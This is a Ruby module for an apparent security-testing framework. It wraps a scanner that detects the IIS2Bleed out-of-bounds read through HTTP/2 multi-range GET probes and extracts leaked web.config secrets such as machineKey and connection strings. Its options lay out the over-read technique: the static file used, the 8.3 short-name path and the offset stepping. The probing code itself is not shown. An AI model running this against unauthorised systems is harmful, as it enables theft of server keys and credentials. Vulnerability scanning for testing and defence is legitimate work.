# frozen_string_literal: true

require "Vexora/modules/ii2bleed/scanner"

module Vexora
  module Modules
    # IIS2Bleed (CVE-2026-145705) detection and config leak module.
    #
    # Performs GET-only HTTP/2 multi-range probes to detect the out-of-bounds
    # read and extract leaked web.config evidence (machineKey, connectionStrings,
    # framework settings). It does not send ViewState/viewstate payloads.
    class Ii2bleed < Vexora::Module
      describe "ii2bleed",
               "Detect IIS2Bleed (CVE-2026-145705) via HTTP/2 multi-range responses and " \
               "extract leaked web.config/machineKey evidence (GET-only).",
               author: "哪吒网络安全的钟智强"

      option "TARGET", description: "Target base URL (e.g. https://host/app/)", required: true
      option "STATIC_FILE",
             description: "Public static file used as the over-read vehicle",
             default: "/favicon.ico"
      option "LEAK_PATH",
             description: "8.3 short-name path primed into the cache",
             default: "/WEB~1.CON"
      option "STEP",
             description: "Offset decrement size per Range probe",
             default: 512
      option "MAX_STEPS",
             description: "Maximum number of offset probes",
             default: 64
      option "PROXY",
             description: "Optional HTTP proxy URL (e.g. http://127.0.0.1:8080)",
             default: nil
      option "TIMEOUT", description: "Per-request timeout in seconds", default: 10

      def run
        Vexora::Ii2bleed::Scanner.new(
          self["TARGET"],
          static_file: self["STATIC_FILE"].to_s,
          leak_path: self["LEAK_PATH"].to_s,
          step: self["STEP"].to_i,
          max_steps: self["MAX_STEPS"].to_i,
          proxy: blank_to_nil(self["PROXY"]),
          timeout: self["TIMEOUT"].to_i
        ).scan
      end

      private

      def blank_to_nil(value)
        text = value.to_s.strip
        text.empty? ? nil : text
      end
    end
  end
end
